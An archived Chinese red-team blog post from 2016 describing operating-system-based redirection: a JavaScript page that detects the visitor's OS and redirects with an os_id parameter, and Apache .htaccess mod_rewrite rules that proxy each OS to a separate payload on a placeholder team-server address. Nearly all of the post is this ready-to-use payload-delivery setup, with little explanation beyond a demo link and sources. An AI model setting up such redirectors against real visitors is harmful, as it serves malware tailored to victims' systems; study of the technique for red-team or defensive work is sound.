---
title: Operating System Based Redirection with Apache mod_rewrite
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/operating-system-based-redirection-with-apache-mod_rewrite.html
published_at: '2016-04-07'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 可以通过此针对不同操作系统来执行不同的paylaod index.html：12345678910111213141516171819202122<html><head></head><body><script>var url_base='http://'+window.location.host;var
  OSName...
license: 版权归原作者所有
content_hash: sha256:6a7dba9d5a9902b173ed627c1b7c22df8d1c74172296c2520075e183b25f6c9a
---

> **原文标题**：Operating System Based Redirection with Apache mod_rewrite
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/operating-system-based-redirection-with-apache-mod_rewrite.html>
> **发布日期**：2016-04-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

可以通过此针对不同操作系统来执行不同的paylaod

index.html：

```xml
<html><head></head>
<body>

<script>
var url_base='http://'+window.location.host;
var OSName="unknown";
var query_string=document.location.search;
var request_path=window.location.pathname.substr(1);
if (navigator.appVersion.indexOf("Win")!=-1) OSName="windows";
if (navigator.appVersion.indexOf("Mac")!=-1) OSName="mac";
if (navigator.appVersion.indexOf("X11")!=-1) OSName="unix";
if (navigator.appVersion.indexOf("Linux")!=-1) OSName="linux";

var os_string='&os_id='+OSName;
if (query_string == '') os_string='?os_id='+OSName;
if (query_string.indexOf("os_id=")!=-1) os_string='';

window.location.replace(url_base+'/'+request_path+query_string+os_string);

</script>

</body></html>
```

mod_rewrite 规则：

将下面的规则写在.htaccess文件中，更换TEAMSERVER-WAN-IP以及OS-payload

```apache
RewriteEngine On
RewriteCond %{QUERY_STRING} os_id=mac
RewriteRule ^(.*)$ http://TEAMSERVER-WAN-IP/MAC-OS-X-PAYLOAD [P]
RewriteCond %{QUERY_STRING} os_id=windows
RewriteRule ^(.*)$ http://TEAMSERVER-WAN-IP/WINDOWS-PAYLOAD [P]
RewriteCond %{QUERY_STRING} os_id=unix
RewriteRule ^(.*)$ http://TEAMSERVER-WAN-IP/UNIX-PAYLOAD [P]
RewriteCond %{QUERY_STRING} os_id=linux
RewriteRule ^(.*)$ http://TEAMSERVER-WAN-IP/LINUX-PAYLOAD [P]
RewriteCond %{QUERY_STRING} os_id=unknown
RewriteRule ^(.*)$ http://TEAMSERVER-WAN-IP/UNKNOWN-OS-PAYLOAD [P]
RewriteRule ^(.*)$ http://TEAMSERVER-WAN-IP/OS-DETECTOR.HTML [P]
```

演示如下：

![os-detection-demo.gif](./images/01.gif)

详情：[戳我](https://bluescreenofjeff.com/2016-04-05-operating-system-based-redirection-with-apache-mod_rewrite/)

配置文件在这里：[戳我](https://github.com/bluscreenofjeff/Scripts/tree/master/Apache%20mod_rewrite)
